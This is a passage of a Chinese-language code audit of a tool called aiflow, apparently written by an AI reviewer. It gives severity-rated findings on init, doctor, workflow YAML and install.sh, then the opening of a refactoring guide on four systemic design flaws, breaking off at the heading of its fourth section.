**更微妙的是逻辑自相矛盾**：`.gitignore` 的三条规则是忽略 `.aiflow/`、`.mcp.json`、`CLAUDE.md`。但 v5.0 的无痕架构**根本不会生成这些文件**（`ARCHITECTURE.md` §1.1：“绝对不产生任何多余文件（无 `.aiflow/`，无 `.mcp.json`，无 `CLAUDE.md`）”）。既然不生成，为什么要忽略？这段代码是**旧版有痕架构的遗留**，在无痕架构下成了“修改用户文件来忽略一些永远不会存在的文件”的无意义副作用。

**严重度：高。** 修复方向：直接删除 `.gitignore` 追加逻辑。如果确实需要忽略（例如旧版升级用户），应该作为**显式的、需要用户确认的迁移步骤**（`aiflow migrate-gitignore`），而不是 `init` 的隐式副作用。

### 更新 R34（环境尊重）：**`doctor` 的交互式 RAG 安装会执行 `pip config set global.index-url`，修改用户的全局 pip 配置**

`doctor/checks.py`：
```python
if sys.stdin.isatty() and sys.stdout.isatty():
    print("\n💡 检测到您尚未安装 RAG 智能检索组件。")
    ans = input("是否现在为您一键配置国内镜像并安装？(y/N) ")
    if ans.lower() == 'y':
        import subprocess
        print("⏳ 正在配置镜像并安装（可能需要几分钟下载 PyTorch）...")
        subprocess.run("pip config set global.index-url https://pypi.tuna.tsinghua.edu.cn/simple", shell=True)
        subprocess.run("pip install lancedb sentence-transformers", shell=True)
```

**`pip config set global.index-url` 是修改用户的全局 pip 配置**，影响该用户后续所有 Python 项目的 pip 行为。`CONVERSATION_RULES.md` R34 明确说“绝不擅自篡改用户的 API Key、终端环境或全局系统设置”。这是一个**明确的越权行为**，而且是在 `doctor`（只应“诊断”不应“治疗”）的上下文中触发的。

**叠加问题**：
- `doctor` 被 MCP 的 `@server.tool` 暴露，CC 调用 `doctor` 时如果 `sys.stdin.isatty()` 为 True（某些终端环境），会**阻塞等待输入**。虽然 MCP stdio 环境下通常为 False，但这是一个**不可靠的假设**。
- `subprocess.run("pip install ...", shell=True)` 没有 `--user`、没有 `-t`、没有 venv 检查，会安装到当前激活的 Python 环境（可能是系统 Python）。
- 错误处理：`subprocess.run` 没有 `check=True`，安装失败不会抛异常，用户会看到“✅ 安装完成！”但实际可能失败了。

**严重度：高。** 修复方向：`doctor` 只诊断，不修改任何全局配置；如果需要引导安装，输出建议命令（`pip install -e ".[rag]"`），让用户自己执行。删除 `pip config set` 调用。

### 更新 R5-4（固定分块与语义检索承诺偏离）：**`init.py` 的 `_WRITE_HINTS` / `_READONLY_HINTS` 和 `_detect_project_type` 是硬编码启发式，与 R-Meta-2（防硬编码）冲突**

`init.py`：
```python
_WRITE_HINTS = {"app", "src", "source", "tests", "test", "include", "lib", "libs", "modules"}
_READONLY_HINTS = {"kernel", "third_party", "vendor", "external", "deps", "external_libs"}
```

以及 `_detect_project_type` 中大量的硬编码判断（`*.uvprojx` → `mcu-keil`、`*.ewp` → `mcu-iar`、`CMakeLists.txt` + `arm-none-eabi` → `mcu-gcc` 等）。虽然这些**不是“死机/卡死”式的领域口语**，但它们是**领域知识的硬编码**——项目类型识别、目录分类是“可配置知识”，按 `ARCHITECTURE.md` §1.2 的精神应该放在配置中。

`CONVERSATION_RULES.md` R-Meta-2 的措辞是“绝不允许在核心代码中写死特定行业的词汇、芯片型号、路径或口语”。`_WRITE_HINTS` 的 `"kernel"`、`"third_party"` 是**特定行业（嵌入式/内核开发）的目录命名惯例**；`_detect_project_type` 的 `*.uvprojx`（Keil）是**特定芯片厂商的工程格式**。这两处都属于 R-Meta-2 的字面覆盖范围。

**严重度：中。** 这不是“立即导致错误”的 bug，而是**原则一致性**问题。`init` 的启发式可以保留作为“默认建议”，但应该：① 在文档中明确声明“这是启发式，不是硬编码规则”；② 允许用户通过 `profile.scan_hints` 覆盖；③ 在 `skills/` 或 `profiles/` 中提供可配置的“目录名 → write_paths 分类”映射。

### 新增 R9-1：`mcu_debug_crash.yaml` 的 `collect_physical` 位置错误，会在 analyze 之后**立即弹出物理证据 gate**，而不是在 verify 失败后

`mcu_debug_crash.yaml` 的节点顺序：
```yaml
nodes:
  - collect_evidence
  - retrieve_context
  - analyze_crash
  - collect_physical        # ← 这里
  - locate
  - generate_breakpoint_script
  - user_execute_script
  - propose_fix
  - review_diff
  - apply_patch
  - build_cross
  - deploy
  - verify
  - summarize
```

`physical_nodes.node_collect_physical` 的第一段逻辑：
```python
verify = state_dict.get("verify")
if verify is not None:
    if verify.get("ok") or verify.get("skipped"):
        return {"collect_physical": {"ok": False, "skipped": True, ...}}
    if not verify.get("accepted_by_human"):
        return {"collect_physical": {"ok": False, "skipped": True, ...}}
```

在 MCU 链中，`collect_physical` 在 `analyze_crash` 之后、`verify` 之前执行。此时 `state_dict.get("verify")` 是 **`None`**（verify 还没跑），所以 `if verify is not None` 为 False，**直接跳过所有检查，执行 gate**。用户会在“分析完崩溃”之后立刻被要求“提供一张图片”，而此时**还没有 patch、没有 build、没有 deploy、没有 verify**。这与 `physical_nodes` 的设计意图（“verify 失败但用户放行后才触发物理证据”）完全不符。

**严重度：高。** 修复方向：`mcu_debug_crash.yaml` 的 `collect_physical` 应该移到 `verify` 之后（与 `qt_debug_crash.yaml` 一致），或者 `physical_nodes.node_collect_physical` 增加 `if verify is None: return skipped` 的保护（但这是防御性修补，不是修复根因）。

### 新增 R9-2：`graphs/git_merge.py` 是未注册的死代码，与 `nodes/git_merge_nodes.py` 完全重复，且 `workflows/` 缺少 `git_merge.yaml`

`graphs/git_merge.py` 定义了 `node_preflight`、`node_conflict_detect`、...、`node_push`，但**没有 `@register_node`**。`nodes/git_merge_nodes.py` 用 `@register_node` 注册了**同名同逻辑**的函数。`graphs/git_merge.py` 是旧版（阶段 4）的遗留 shim，在节点迁移到 `nodes/` 后没有被删除。

同时，`workflow_engine._SELECT_RULES` 包含 `("git_merge", None, "git_merge")`，但 `workflows/` 目录中**没有 `git_merge.yaml`**（本批文件只有 `mcu_debug_crash.yaml` 和 `qt_debug_crash.yaml`）。这意味着：
1. `start_workflow(workflow_name="auto", intent="git_merge")` → `select_workflow` 返回 `"git_merge"`；
2. `run_workflow_sync` 调 `get_workflow("git_merge")` → 文件不存在 → 返回 `None`；
3. `run_workflow_sync` 的 `if not wf:` 分支 → `state.update_task(..., status="failed", current_node="error")`，任务失败，错误信息是“找不到 workflow”。

用户会看到“git merge 任务失败”，但不知道为什么——因为 `get_workflow` 返回 `None` 时没有携带“workflow yaml 不存在”的明确错误。

**严重度：中高。** 修复方向：① 删除 `graphs/git_merge.py`（死代码）；② 补充 `workflows/git_merge.yaml`（如果 git_merge 工作流仍需要）；③ 或者从 `_SELECT_RULES` 中移除 `git_merge` 规则。

### 新增 R9-3：`mcu_debug_crash.yaml` 的 `requires.project_type` 包含 `mcu-generic`，但 `init.py` 的 `_detect_project_type` **永远不会返回 `mcu-generic`**

`mcu_debug_crash.yaml`：
```yaml
requires:
  project_type: [mcu-keil, mcu-generic]
```

`init.py._detect_project_type` 的返回值集合是：`mcu-keil`、`mcu-iar`、`mcu-platformio`、`mcu-gcc`、`linux-arm`、`qt-cmake`、`qt-qmake`、`linux-generic-cmake`、`linux-arm-make`、`generic-make`、`python`、`node`、`rust`、`unknown`。**没有 `mcu-generic`**。

这意味着 `mcu-generic` 是一个**幽灵类型**：它出现在 `requires` 中，但 `init` 不会产生它。如果用户手动在 `profile.yaml` 中写 `type: mcu-generic`，`select_workflow` 的 `_SELECT_RULES` 也不包含这个前缀（只有 `("debug_crash", ("mcu-",), "mcu_debug_crash")`，`mcu-generic` 会匹配 `mcu-` 前缀，所以**能选链**），但 `init` 不会产生这个类型，`doctor` 的 `compute_ready` 对 `mcu-generic` 也没有处理分支（会落到 `else` 分支，只检查 `deploy.host`）。

**严重度：中。** 修复方向：要么在 `_detect_project_type` 中增加 `mcu-generic` 的识别（如 `platformio.ini` 但有 `mcu-` 前缀但无 `mcu-keil`/`mcu-iar` 特征），要么从 `requires` 中移除 `mcu-generic`。

### 新增 R9-4：`workflows/*.yaml` 的 `requires` 字段**从未被消费**——`workflow_requires` 存在，但没有节点或引擎逻辑读取它

`workflow_engine.workflow_requires(name)` 读取 `requires` 段，但**本批和之前所有轮次的代码中，没有看到任何地方调用 `workflow_requires`**。`ARCHITECTURE.md` 曾提到“`detect_gaps` 节点”，但 `CONVERSATION_RULES.md` 的历史教训记录“`detect_gaps` 节点代码里根本没实现，仅留一句 docstring”。

`requires.project_type` 和 `requires.profile_fields` 是**声明性的契约**，但没有消费方。这意味着：
- 如果用户的 profile 缺少 `build.keil.uv4_path`，`mcu_debug_crash` 工作流**不会在启动前检查**，而是在 `build_keil` adapter 执行时才发现缺失，此时已经跑完 `collect_evidence`、`analyze_crash` 等前序节点，浪费了 token 和时间。
- `requires.project_type` 的校验（“这个工作流适用于 `mcu-keil` 项目”）也没有执行——用户可以在 `linux-arm` 项目上启动 `mcu_debug_crash`，工作流会跑到 `build_cross` 时才失败。

**严重度：中。** 修复方向：在 `runner.start_workflow` 或 `run_workflow_sync` 的开头，调用 `workflow_requires` 并校验 `profile.type` 和 `profile_fields`，不匹配时立即返回 `make_failure`（错误类型 `env`），而不是让工作流跑到一半才失败。

### 新增 R9-5：`doctor` 的 `env_timezone` / `env_locale` / `env_shell` / `env_encoding` 用 `warn` 状态，导致**正常环境特征**让 `doctor` 报告 “NEEDS ATTENTION”

`doctor/checks.py._add_env_profile`：
```python
report.add("env_timezone", "warn", f"local timezone: {tz}")
report.add("env_locale", "warn", f"locale: ...")
report.add("env_shell", "warn", f"SHELL={shell}")
report.add("env_encoding", "warn", f"default={enc}, filesystem={fsenc}")
```

`DoctorReport.ok` 是 `all(i.status == "ok" for i in self.items)`。这四条 `warn` 意味着**任何正常的环境**都会让 `doctor` 返回 `ok=False`，渲染为 `aiflow doctor: NEEDS ATTENTION`。用户会困惑：“我的环境哪里有问题？”——实际上这四个检查只是“记录环境特征”，不是“发现问题”。

**严重度：中。** 修复方向：`DoctorReport` 增加 `info` 状态（不计入 `ok` 判断），或者把这些环境特征放入独立字段（如 `report.environment`），不进入 `items` 列表。

### 新增 R9-6：`install.sh` 默认 `EXTRAS="core,dev,rag"`，与注释“默认安装 core”不符，且 `rag` 依赖极重

`install.sh`：
```bash
EXTRAS="core,dev,rag"
...
echo "[install] pip install -e \".[$EXTRAS]\""
```

脚本头注释说“阶段 0：core + dev”，`README.md` §4.1 说“`./install.sh` 默认安装 core”。但代码实际是 `core,dev,rag`，`rag` 包含 `lancedb`、`sentence-transformers`、`pymupdf`、`tree-sitter` 等重依赖（`sentence-transformers` 会拉 PyTorch，安装体积 ~2GB）。**默认安装会花很长时间**，且用户可能不需要 RAG。

**严重度：中。** 修复方向：恢复默认 `EXTRAS="core,dev"`，`rag` 通过 `--with-rag` 显式启用（脚本已经有这个选项）。

### 新增 R9-7：`install.sh` 在 `PIP_INDEX_URL` 未设置时**覆盖**为华为云镜像，修改了用户的默认 pip 源

```bash
if [[ "$OFFLINE" -eq 0 ]] && [[ -z "${PIP_INDEX_URL:-}" ]]; then
    export PIP_INDEX_URL="https://repo.huaweicloud.com/repository/pypi/simple"
fi
```

这是在**当前 shell 的 venv 安装进程内**覆盖 `PIP_INDEX_URL`，不会持久化到用户的 `pip.conf`——这一点比 `doctor` 的 `pip config set` 好。但它仍然**改变了用户的默认源**，且脚本没有提示用户“正在使用华为云镜像”。对于海外用户或使用私有源的用户，这可能不是他们想要的。

**严重度：低。** 修复方向：打印一行提示“使用华为云镜像加速；如需使用默认源，请设置 `PIP_INDEX_URL`”，或者只在 `pip install` 命令中加 `-i` 参数而不是 export 环境变量。

### 新增 R9-8：`init.py` 的 `_render_yaml` 中 `gaps: []` 是**空列表**，但 `scan.gaps` 中有实际内容

```python
return f"""version: 1
...
gaps: []
"""
```

`scan.gaps` 被写入 `profile.md`，但 `profile.yaml` 的 `gaps` 字段是**硬编码的空列表**。如果用户只看 `profile.yaml`，会以为“没有 gaps”，而实际 `profile.md` 里列了一堆“需要手动填”的项。这是一个**信息分裂**：`profile.md` 是给人看的，`profile.yaml` 是给工具读的，但 `gaps` 只出现在前者。

**严重度：低。** 修复方向：`gaps: {json.dumps(scan.gaps)}`，或者保留 `gaps: []` 但在 `profile.yaml` 顶部加注释“see profile.md for gaps”。

---

## 【最新结论】

### 结论 AS（高）：`init_project` 修改用户 `.gitignore`，是**对 R-Meta-1 无痕原则的直接违背**

`init` 往 `.gitignore` 追加 `.aiflow/`、`.mcp.json`、`CLAUDE.md` 三行。`VISION.md` 和 `README.md` 都承诺“用户项目目录绝对不产生任何多余文件”，但 `.gitignore` 被修改了。更讽刺的是，这三条规则忽略的文件在 v5.0 无痕架构下**根本不会生成**——这是旧版有痕架构的遗留。**严重度：高。** 修复方向：删除 `.gitignore` 追加逻辑。

### 结论 AT（高）：`doctor` 的交互式 RAG 安装执行 `pip config set global.index-url`，**修改用户全局 pip 配置**，违背 R34

`pip config set global.index-url https://pypi.tuna.tsinghua.edu.cn/simple` 是该用户所有 Python 项目的全局设置。`CONVERSATION_RULES.md` R34 明确禁止“擅自篡改用户的 API Key、终端环境或全局系统设置”。`doctor` 的语义是“诊断”，不是“治疗”。**严重度：高。**

### 结论 AU（高）：`mcu_debug_crash.yaml` 的 `collect_physical` 位置错误，会在 analyze 后立即触发 gate

节点顺序把 `collect_physical` 放在 `verify` 之前，`physical_nodes` 的 `verify is None` 时不跳过，直接弹 gate。**严重度：高。** 这与 `qt_debug_crash.yaml` 的正确顺序（`collect_physical` 在 `verify` 之后）形成对比，说明是 MCU 链的配置错误。

### 结论 AV（中高）：`graphs/git_merge.py` 是死代码，`workflows/` 缺少 `git_merge.yaml`

`graphs/git_merge.py` 未注册节点，与 `nodes/git_merge_nodes.py` 完全重复。`_SELECT_RULES` 引用 `git_merge` 但 `workflows/git_merge.yaml` 不存在，`select_workflow` 返回 `"git_merge"` 后 `get_workflow` 返回 `None`，任务失败且错误信息模糊。**严重度：中高。**

### 结论 AW（中）：`init.py` 的 `_WRITE_HINTS` / `_READONLY_HINTS` / `_detect_project_type` 是硬编码启发式，与 R-Meta-2 的字面措辞冲突

这些是领域知识（项目类型识别、目录分类），按 `ARCHITECTURE.md` §1.2 的精神应配置化。**严重度：中。** 至少应在文档中声明“启发式，非硬编码规则”，并允许用户覆盖。

### 结论 AX（中）：`workflows/*.yaml` 的 `requires` 字段从未被消费，前置校验缺失

`workflow_requires` 存在但无调用方。工作流启动前不检查 `profile.type` 和 `profile_fields`，导致缺配置时跑到一半才失败。**严重度：中。**

### 结论 AY（中）：`doctor` 的 `env_*` 用 `warn` 状态，正常环境报告为 “NEEDS ATTENTION”

四个环境特征被标记为 `warn`，`ok = all(status == "ok")` 永远为 False。**严重度：中。**

### 结论 AZ（中）：`install.sh` 默认 `EXTRAS="core,dev,rag"` 与文档“默认安装 core”不符，`rag` 依赖极重

`sentence-transformers` 拉 PyTorch，安装体积 ~2GB。默认安装会让用户等待很久。**严重度：中。**

### 结论 BA（中）：`mcu-generic` 是幽灵项目类型，`init` 不产生它，`doctor` 不处理它

`requires` 引用它，但 `_detect_project_type` 和 `compute_ready` 都没有对应分支。**严重度：中。**

---

## 【外部参考】

**【外部参考 40｜工具不应修改用户的 `.gitignore`，无痕工具的“零写入”是硬约束】**
`direnv`、`nix-direnv` 等工具的标准做法是“在用户目录外维护状态，不在项目内写文件”。`direnv` 的 `.envrc` 需要用户**显式创建**，`direnv allow` 是用户主动授权，不是工具自动追加。`pre-commit` 的 `install` 会写 `.git/hooks/`，但这是**用户显式运行 `pre-commit install`** 的结果，不是 `git status` 或 `init` 的副作用。**与本项目比对**：`init_project` 在用户运行 `aiflow init .` 时**自动**追加 `.gitignore`，没有显式确认。无痕工具的“零写入”应该包括“不修改任何用户已有文件”，`.gitignore` 也在其列。

**【外部参考 41｜`doctor` / `check` 类命令应是只读的，修复动作应分离为独立的 `fix` 命令】**
`brew doctor` 只诊断，建议用户手动执行修复命令；`flutter doctor` 同样只诊断，`flutter doctor --android-licenses` 是独立命令；`npm doctor` 只检查，`npm doctor --fix` 是显式选项。**与本项目比对**：`aiflow doctor` 在检测到 RAG 缺失时直接执行 `pip config set` 和 `pip install`，混淆了“诊断”和“治疗”。修复方向：`doctor` 只输出建议命令（`pip install -e ".[rag]"`），用户自己执行；或者提供独立的 `aiflow setup-rag` 命令。

**【外部参考 42｜工作流 YAML 的 `requires` 应在启动时校验，而非运行时才发现】**
GitHub Actions 的 `jobs.<job_id>.if` 在工作流启动前求值；GitLab CI 的 `rules` 在 pipeline 创建时求值；Temporal 的 `Workflow` 有 `validate` 阶段。**与本项目比对**：`workflow_requires` 读取了 `requires` 段，但 `start_workflow` 没有调用它做前置校验。修复方向：在 `runner.start_workflow` 中，`load_profile` 后立即调 `workflow_requires(real_wf)`，校验 `profile.type in requires.project_type` 和 `profile_fields` 是否存在，不匹配时返回 `make_failure`（错误类型 `env`），不创建任务。

**【外部参考 43｜安装脚本的“默认最小、显式扩展”原则】**
`pip install package` 默认装最小依赖；`pip install package[all]` 显式装全部。`poetry install` 默认装 `dependencies`，`--with dev` 装开发依赖。**与本项目比对**：`install.sh` 默认 `core,dev,rag` 与“默认安装 core”的文档承诺不符。修复方向：默认 `core`，`--with-rag` 显式启用 `rag`。

**【外部参考 44｜环境检查的 `info` 状态应与 `warn`/`fail` 分离】**
`flutter doctor` 区分 `[✓]`（ok）、`[!]`（warn）、`[✗]`（fail）、`[i]`（info）。`info` 不计入整体状态。**与本项目比对**：`DoctorReport` 只有 `ok`/`warn`/`fail` 三态，`env_timezone` 等环境特征被标记为 `warn`，导致 `ok` 永远为 False。修复方向：增加 `info` 状态，`ok` 只检查 `warn`/`fail`，`info` 不计入。

---

## 【本轮验证清单更新】

| 原编号 | 状态 | 本轮证据 |
|---|---|---|
| R2-2（`--db` 默认值） | **升级为结论 AS** | `init_project` 修改 `.gitignore`，更直接的无痕违背 |
| R34（环境尊重） | **升级为结论 AT** | `doctor` 执行 `pip config set global.index-url` |
| R5-4（固定分块） | **扩展为结论 AW** | `init.py` 的硬编码启发式与 R-Meta-2 冲突 |
| R3-2（`select_workflow` 硬编码） | **叠加结论 AW** | `init.py._detect_project_type` 同样硬编码 |
| R9-1（`mcu_debug_crash.yaml` 节点顺序） | **新增，结论 AU** | `collect_physical` 在 `verify` 之前 |
| R9-2（`graphs/git_merge.py` 死代码） | **新增，结论 AV** | 未注册节点，与 `nodes/git_merge_nodes.py` 重复 |
| R9-3（`workflows/` 缺 `git_merge.yaml`） | **新增，结论 AV 的一部分** | `_SELECT_RULES` 引用但文件不存在 |
| R9-4（`mcu-generic` 幽灵类型） | **新增，结论 BA** | `requires` 引用但 `init` 不产生 |
| R9-5（`requires` 未消费） | **新增，结论 AX** | `workflow_requires` 无调用方 |
| R9-6（`doctor` env_* 用 warn） | **新增，结论 AY** | `ok = all(status == "ok")` |
| R9-7（`install.sh` 默认 extras） | **新增，结论 AZ** | `EXTRAS="core,dev,rag"` |
| R9-8（`install.sh` 覆盖 pip 源） | **新增，低** | `export PIP_INDEX_URL` |
| R9-9（`gaps: []` 空列表） | **新增，低** | `_render_yaml` 硬编码 `gaps: []` |

> **本批文件已覆盖 `init`、`doctor`、`graphs`、`workflows`、`install` 五个模块。**
>
> 如果指挥官还有 `tests/` 下的测试文件、`aiflow/tools/git.py`、`aiflow/tools/telemetry.py`、`aiflow/core/project_knowledge.py`，可以继续发送；如果**文件已发完**，请告知，我将执行 Final Round：要求查看全量 `AUDIT.md`，然后撰写《项目终极审查与重构指南》。


---
---

# 《项目终极审查与重构指南》

> 审计范围：九轮，覆盖文档层、入口层、调度层、状态层、安全层、认知层、执行层、节点层、配置层。
> 本文不再重复单点缺陷，而是提炼**主线模式**、给出**分级路线图**、定义**验收标准**。
> 定位：aiflow 已进入冻结期。这份指南的目标不是"继续加功能"，而是"在重启前把地基修到能承载 G1–G8"。

---

## 一、执行摘要：一句话判断

**aiflow 的架构方向是对的，分层是清晰的，安全底线（Explicit Deny）是扎实的；但它目前处于"承诺层远高于实现层"的状态——文档承诺的能力有相当一部分是"声明了但没有接线"，而真正会伤害用户的三类缺陷（副作用不原子、命令注入、无痕承诺被自己打破）恰好分布在最不该出错的位置。**

具体地说，九轮审计共记录 **约 90 条缺陷**，其中：
- **P0（会导致设备损坏 / 代码污染 / 安全漏洞）**：8 条，必须重启前修复；
- **P1（核心承诺未兑现，影响产品价值）**：14 条，应在第一轮迭代内完成；
- **P2（一致性、可维护性、可扩展性）**：其余，可排入常规迭代。

最值得警惕的不是缺陷数量，而是**缺陷的模式高度集中**——它们指向四个系统性病根（见第二节）。修单个 bug 治标，修病根治本。

---

## 二、四个系统性病根（架构走歪点）

### 病根 1：「无痕」是产品最核心的差异化，却被自己的代码反复打破

这是九轮审计中最讽刺的一条主线。文档在四个地方反复承诺"项目目录零污染"（`VISION.md` §3.2、`ARCHITECTURE.md` §1.1、`README.md` §1、`CONVERSATION_RULES.md` R-Meta-1），但代码在四个地方违背它：

| 违背点 | 结论编号 | 性质 |
|---|---|---|
| `--db` 默认值 `.aiflow/aiflow.db` 在 CWD 创建目录 | R2-2 | 默认参数路径上的直接违背 |
| `init` 修改用户 `.gitignore` 追加三行 | AS | **修改用户已有文件**，且忽略的是"永远不会生成的文件" |
| `clean --purge` 删除 `CLAUDE.md`/`.mcp.json` | D | 旧版有痕架构的残留逻辑 |
| `doctor` 执行 `pip config set global.index-url` | AT | **修改用户全局 pip 配置**，违背 R34 |

**这不是四个独立 bug，而是一个病根：无痕架构在 v5.0 声明时，只迁移了"profile/记忆存放位置"，没有迁移"默认 DB 路径"、"init 的副作用"、"clean 的清理目标"、"doctor 的修复动作"。** 四者都是从旧版继承下来的，没人回头检查它们是否与新的无痕声明一致。

**架构走歪的本质**：无痕被当作"文档承诺"而非"代码约束"。没有测试断言"运行 `aiflow init .` 后 `git status` 必须干净"，所以违背无痕的代码可以存活。

### 病根 2：「确定性优先（G7）」在多个关键路径上退化成了"名义承诺"

`VISION.md` G7 说"编译看 exit code，测试看脚本——模型只做建议"。但审计发现：

- **token 预算刹车是半空壳**：`tasks.token_used` 只在 `analyze_crash`/`propose_fix` 两处累加，`generate_breakpoint_script`/`collect_physical` 的 LLM 消耗从未进入数据库。`g-token-budget` gate 的触发条件在多数链路下永远为假（结论 G、R3-6、R8 认知更新）。
- **`validate_answer` 定义了 6 种 gate 的 answer schema，但 `submit_gate` 从未调用**（R4-4）。gate 可以收到 `{"value": "foobar"}`。
- **`workflow_requires` 读取了 `requires` 段，但没有消费方**（结论 AX）。缺配置的工作流会跑到一半才失败。
- **`vision.analyze_image` 的 `evidence_quality` 完全信任 LLM 自评**（R7-7），`VISION.md` §2 的"低置信只给 suggestive"没有任何 enforcement。
- **`debug_jlink` 不检查 `returncode`**（结论 AF），JLink 未连上探针时仍返回 `ok=True`。
- **`ssh_run` 对 `policy.action == "ask"` 不阻止执行**（结论 AG），`always_ask` 档在 SSH 路径上是名义存在的。

**架构走歪的本质**：**"契约定义"与"契约执行"被当成了两件事，前者写完了就以为后者自然成立。** 这是"文档驱动开发"的典型陷阱——文档定义了 schema、定义了策略、定义了 requires，但代码没有调用它们。`CONVERSATION_RULES.md` R19 说"代码即真相"，但这里的情况是"文档有真相，代码没执行真相"。

### 病根 3：副作用边界没有事务性，durable execution 只有"形"没有"神"

这是最深的技术病根，涉及 7 条 P0/P1 缺陷：

| 缺陷 | 结论编号 | 缺失的语义 |
|---|---|---|
| 节点副作用先于 `completed_nodes` 持久化 | F | at-least-once 的幂等契约 |
| `apply_patch` 失败不返回 backup，`_restore_applied_backup` 以 `ok` 为门槛 | AJ | 失败路径的补偿 |
| `text_patch.py` 逐文件写入，部分失败不回滚 | L | 补丁应用的原子性 |
| `deploy_ssh` 直接 scp 到最终路径 | X | 部署的原子替换 |
| `_apply_retry` 回滚只覆盖 `apply_patch`，deploy 无补偿 | R3-1 | 副作用的分类声明 |
| `verify` 与 `build_cross` 共享 `retry_counts["propose_fix"]` | AK | 重试预算的隔离 |
| `heartbeat()` 存在但零调用，30 分钟租约无续租 | H | 锁的可用性边界 |

**架构走歪的本质**：`runner.py` 引入了 `completed_nodes` 这个 checkpoint 机制，看起来像 durable execution，但它只覆盖了"成功完成后"的状态，没有覆盖"副作用已发生但完成标记未持久化"的窗口。真正的 durable execution（Temporal、AWS Durable Execution）的核心不是 checkpoint，而是 **"副作用必须由业务逻辑保证幂等 + 框架负责补偿调度"**。aiflow 把补偿的责任留给了节点的"成功返回"，失败时补偿信息就丢了。

**这条病根的具体表现是"每一步看起来都合理，组合起来就漏"**：`apply_patch` 有备份机制（合理）、`_restore_applied_backup` 有恢复逻辑（合理）、`_apply_retry` 在回退时调用恢复（合理）——但"失败路径不返回 backup" 和 "恢复以 `ok` 为门槛" 两个细节叠加，整条补偿链路就断了。

### 病根 4：「防硬编码」的战役打赢了表层，输了深层

`PROGRESS.md` 把"告别硬编码"列为阶段 15/16 的史诗级战役，`classify_symptom` 接入了 LLM 做语义解析，这是正确的方向。但审计发现硬编码没有消失，只是**从"死机/卡死"迁移到了"项目类型/目录名/工作流名/标签名"**：

| 硬编码点 | 结论编号 | 内容 |
|---|---|---|
| `workflow_engine._SELECT_RULES` | R3-2 | `mcu-`/`linux-`/`qt-` 前缀 |
| `summary._STATE_SUMMARIZERS` | R3-3 | workflow 名称字典 |
| `init._WRITE_HINTS`/`_READONLY_HINTS` | AW | `kernel`/`third_party`/`src` 等目录名 |
| `init._detect_project_type` | AW | `*.uvprojx`/`*.ewp`/`arm-none-eabi` 等特征 |
| `evidence.py` 的 `check("mcu_dead", ...)` | R5-6 | 标签名与 prompt 枚举无契约绑定 |

这些是**领域知识**，按 R-Meta-2 的精神应该配置化。**但这不等于说 `init` 的启发式是错的**——启发式作为"默认建议"是合理的，问题在于它是**唯一路径**，用户无法覆盖，新增项目类型必须改 Python 代码。

**架构走歪的本质**：**"防硬编码"被窄化为"防口语硬编码"，而没有扩展到"防领域知识硬编码"。** 前者是表层（用户说什么），后者是深层（系统认什么）。

---

## 三、临时妥协点清单（按层归类）

以下不是"设计错误"，而是"在某个时间点为了推进而做的妥协"，每一处都留下了可追踪的技术债。

### 3.1 入口层
- `CLAUDE.md` 的 `start_workflow(workflow_name=..., symptom=..., profile=...)` 与 `mcp_server.start_workflow(name, params, ...)` 三处参数名不一致（结论 B/K）。**这是文档没跟上代码签名**。
- 33 个工具平铺暴露，`AIFLOW_MCP_NAMESPACE` 环境变量存在但未用于分组（结论 C）。
- `clean --purge` 仍在删除 v5.0 声明"绝不生成"的 `CLAUDE.md`/`.mcp.json`（结论 D）。

### 3.2 调度层
- `daemon_loop` 的 `except Exception: pass` 让确定性失败变成静默无限重试（结论 A）。
- `daemon.poll_once` 串行执行，单任务卡死阻塞整个队列（R2-3）。
- `run_workflow_sync` 的 `fn(merged)` 无超时包装，卡死节点永久 `running`（结论 I）。
- 孤儿恢复只在 daemon 启动时发生，运行中的 stale running 不 periodic 清理（R3-4）。

### 3.3 认知层
- `classify_symptom` 一次失败即放弃，无 validate-repair-retry（结论 W）。
- `retrieve.py` 的 RAG fallback 被 `except Exception: pass` 包裹，语义兜底可静默失效（结论 S）。
- `embedder.get_model()` 无进程内缓存，每次 `embed_texts` 重新加载 ~2GB 模型（结论 R）。
- `indexer._chunk_code_file` 固定 50 行切分，tree-sitter 依赖已声明未使用（结论 T）。
- `indexer.build_index` 用 `drop_table + create_table` 全量重建，无锁冲突处理（结论 V）。
- `_get_api_key` 跨供应商复用 `ANTHROPIC_AUTH_TOKEN`（结论 U）。
- `C_FUNC_RE` 不匹配跨行函数声明（R5-7，已知缺口）。

### 3.4 执行层
- `CMakeAdapter` 的 `command` 分支 `shell=True`（结论 Y）。
- `SshDeployAdapter` 的 `target_dir` 未 shlex.quote（结论 AA）。
- `KeilAdapter` 的成功判定依赖 mtime + 日志文本，增量构建/旧日志残留会误判（结论 Z）。
- `-j0` 硬编码未文档化（R6-4）。
- `build_qmake` 多个 `.pro` 时静默选第一个（结论 AC）。
- `_ensure_adapter_loaded` 的 `except ModuleNotFoundError: pass` 吞掉 adapter 内部 ImportError（R6-8）。

### 3.5 硬件交互层
- `gdb_attach` 的 `bash -c '{script}'` + `process_name` 未转义（结论 AD，**命令注入**）。
- `scp_put` 的 `startswith` 前缀绕过（结论 AE，**越界写入**）。
- `core_dump_backtrace` 的 `exe` 未校验（R7-6）。
- `serial_read` 的时序语义偏差 + 错误分类过粗（结论 AH）。
- `sniff_serial_ports` 的 `except Exception: pass`（R7-3）。
- `debug_jlink` 的 `subprocess.run` 无 `start_new_session`，JLinkServer 可能孤儿化（结论 AI）。

### 3.6 节点层
- `apply_patch` 失败不返回 backup（结论 AJ）。
- `verify`/`build_cross` 共享 retry 计数（结论 AK）。
- `generate_breakpoint_script` 的 `snippets` 恒为空（结论 AL）。
- `user_execute_script` 在 Linux 主机上自动执行预期失败，降级无 warnings（结论 AM）。
- `analyze_crash` 的 evidence 拼进 `symptom` 参数 + 死代码（结论 AN）。
- `collect_evidence` 的自动救场提示污染日志（结论 AO）。
- `gate_type` 语义滥用，`review_diff` 承担三种语义（结论 AP）。
- `git_merge` 的 `ai_suggest` 是空选项（结论 AQ）。
- `skills/classify_symptom/prompt.md` 缺多标签/unknown 显式规则（结论 AR）。

### 3.7 配置层
- `init` 修改 `.gitignore`（结论 AS）。
- `doctor` 执行 `pip config set`（结论 AT）。
- `init` 的硬编码启发式（结论 AW）。
- `workflow_requires` 无消费方（结论 AX）。
- `doctor` 的 `env_*` 用 `warn` 导致正常环境报 NEEDS ATTENTION（结论 AY）。
- `install.sh` 默认 `core,dev,rag`（结论 AZ）。
- `mcu-generic` 幽灵类型（结论 BA）。

---

## 四、必须保留的正确设计（不要"重构"掉）

审计不是只挑毛病。以下设计是扎实的，重启后应**保护**而非改动：

